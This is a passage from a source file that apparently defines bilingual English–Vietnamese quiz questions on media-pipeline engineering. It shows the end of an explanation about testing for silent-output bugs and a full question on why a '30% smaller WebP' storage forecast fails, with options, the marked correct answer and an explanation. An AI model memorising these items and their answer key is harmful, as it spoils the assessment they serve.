            'Một bài test hữu ích cho bug output câm phải THẤT BẠI ngay khi bug xuất hiện. Cả ba lỗi ở đây đều trả về bình thường và ghi ra file hợp lệ về cấu trúc, nên phương án 1 ("không ném lỗi", "mã thoát 0", "HTTP 200") vẫn xanh ngay cả khi cả ba bug đều đang sống. Ba khẳng định ở phương án 2 kiểm các thuộc tính quan sát được trên <em>hiện vật đầu ra</em> sẽ lập tức sai khi một bước hỏng: ảnh dọc orientation 6 sẽ ra nằm ngang nếu thiếu <code>.rotate()</code>; GIF động sụp về một trang nếu thiếu <code>{ animated: true }</code> ở constructor; và đo lại âm thanh nhỏ tiếng sẽ ra độ to gốc thay vì LUFS mục tiêu nếu lượt 2 không áp các giá trị đo. Phương án 3 chỉ kiểm lại các chốt chặn đầu vào bảo mật vốn đã có unit test theo đề bài và không bắt được lỗi sai output câm. Phương án 4 là cái bẫy golden file: so từng byte vỡ liên tục mỗi lần nâng cấp encoder và thường bị sinh lại theo phản xạ.',
          ),
        }),

        // q50 · đáp án 2
        mcq({
          prompt: B(
            'A design doc states "WebP is 30% smaller than JPEG, so switching saves us 30% of image storage". Four files were measured through the same pipeline and produced ratios of 0.034, 0.311, 0.134 and 1.241 against their sources. What is wrong with the claim?',
            'Một tài liệu thiết kế viết "WebP nhỏ hơn JPEG 30%, nên chuyển sang sẽ tiết kiệm 30% dung lượng ảnh". Bốn file được đo qua cùng một pipeline và cho ra các tỉ lệ 0,034 · 0,311 · 0,134 và 1,241 so với nguồn của chúng. Khẳng định đó sai ở đâu?',
          ),
          options: [
            B(
              'The 30% figure is merely outdated rather than wrong in kind: newer libwebp encoders widened WebP\'s lead over JPEG since that benchmark was published, so the true storage saving is larger and the design doc is simply being conservative.',
              'Con số 30% chỉ hơi lỗi thời chứ không sai về bản chất: các bản libwebp mới đã nới rộng lợi thế của WebP so với JPEG kể từ khi số liệu đó được công bố, nên mức tiết kiệm thật còn lớn hơn và tài liệu chỉ đang ước tính thận trọng.',
            ),
            B(
              'The four ratios only look wide because they compare against raw sources instead of a matched-quality JPEG re-encode; once measured properly against JPEG, all four files cluster tightly around 0.7 and the 30% storage forecast holds.',
              'Bốn tỉ lệ trông chênh rộng chỉ vì so với file nguồn gốc thay vì bản JPEG encode lại ở cùng mức chất lượng; nếu đo đúng chuẩn so với JPEG thì cả bốn file sẽ tụm sát quanh 0,7 và dự báo tiết kiệm 30% dung lượng vẫn đứng vững.',
            ),
            B(
              'Aside from mixing raw sources (including PNG and resize) rather than matched-quality JPEGs, ratios depend on content, size, and settings — not just format (one JPEG grew to 1.241×). Benchmark your own bucket first.',
              'Ngoài việc các tỉ lệ này so với nguồn gồm PNG và resize chứ không so WebP với JPEG cùng chất lượng, tỉ lệ nén phụ thuộc nội dung, kích thước và thiết lập chứ không riêng định dạng (một JPEG còn tăng 1,241×). Hãy đo trên bucket của bạn trước.',
            ),
            B(
              'The only flaw is applying the percentage to existing storage instead of new growth: because re-encoding applies only to newly uploaded images while old objects remain untouched, the doc should forecast 30% off monthly storage growth instead.',
              'Điểm sai duy nhất là áp tỉ lệ đó lên toàn bộ dung lượng sẵn có thay vì phần tăng trưởng mới: vì lượt nén mới chỉ chạy trên ảnh tải lên về sau còn object cũ giữ nguyên, tài liệu chỉ cần sửa thành tiết kiệm 30% tốc độ tăng dung lượng hằng tháng.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Two distinct flaws undermine the design doc\'s forecast. First, the four pipeline ratios (0.034 to 1.241) compare resized WebP outputs against mixed raw sources (including a 4032 px photo and PNG files), not WebP against matched-quality JPEG. Second, even in a fair matched-quality WebP-vs-JPEG comparison, a compression ratio is a property of specific content, dimensions, and encoder settings — not a fixed constant of a format. One already-optimized small JPEG even came out 24% <em>larger</em> (1.241×) after re-encoding. Quoting a generic "30% smaller" published on somebody else\'s corpus cannot reliably predict your storage bill; pull a sample of real files from your own bucket, run your exact pipeline, and use your own numbers. Option 1 blindly defends a headline figure. Option 2 rightly notices the mixed-source comparison, but falsely claims matched-quality JPEG ratios would cluster tightly around 0.7 across diverse content. Option 4 corrects the growth-vs-total arithmetic while still treating 30% as a universal constant.',
            'Có hai vấn đề làm dự báo trong tài liệu thiết kế đứng không vững. Thứ nhất, bốn tỉ lệ đo được (0,034 đến 1,241) là kết quả WebP sau resize so với nhiều loại file nguồn khác nhau (gồm cả ảnh 4032 px và file PNG), chứ không phải so WebP với JPEG ở cùng mức chất lượng. Thứ hai, ngay cả khi so ngang chất lượng giữa WebP và JPEG, tỉ lệ nén vẫn phụ thuộc mạnh vào nội dung cụ thể, kích thước ảnh và thiết lập encoder — không phải hằng số cố định của định dạng (một file JPEG nhỏ đã tối ưu sẵn thậm chí còn phình thêm 24%, đạt 1,241×). Trích con số chung "nhỏ hơn 30%" đo trên tập ảnh của người khác không thể dự báo chính xác hoá đơn lưu trữ của bạn; hãy lấy mẫu thật từ chính bucket của mình, chạy đúng pipeline rồi đọc số liệu thật. Phương án 1 bênh vực con số chung một cách mù quáng. Phương án 2 nhận ra đúng điểm so với nguồn gốc nhưng lại khẳng định sai rằng đo lại với JPEG cùng chất lượng sẽ tụm sát quanh 0,7 trên mọi loại nội dung. Phương án 4 chỉ sửa phép tính tăng trưởng so với tổng dung lượng mà vẫn coi 30% là hằng số phổ quát.',
          ),
        }),

      ],
    },
  ],
};
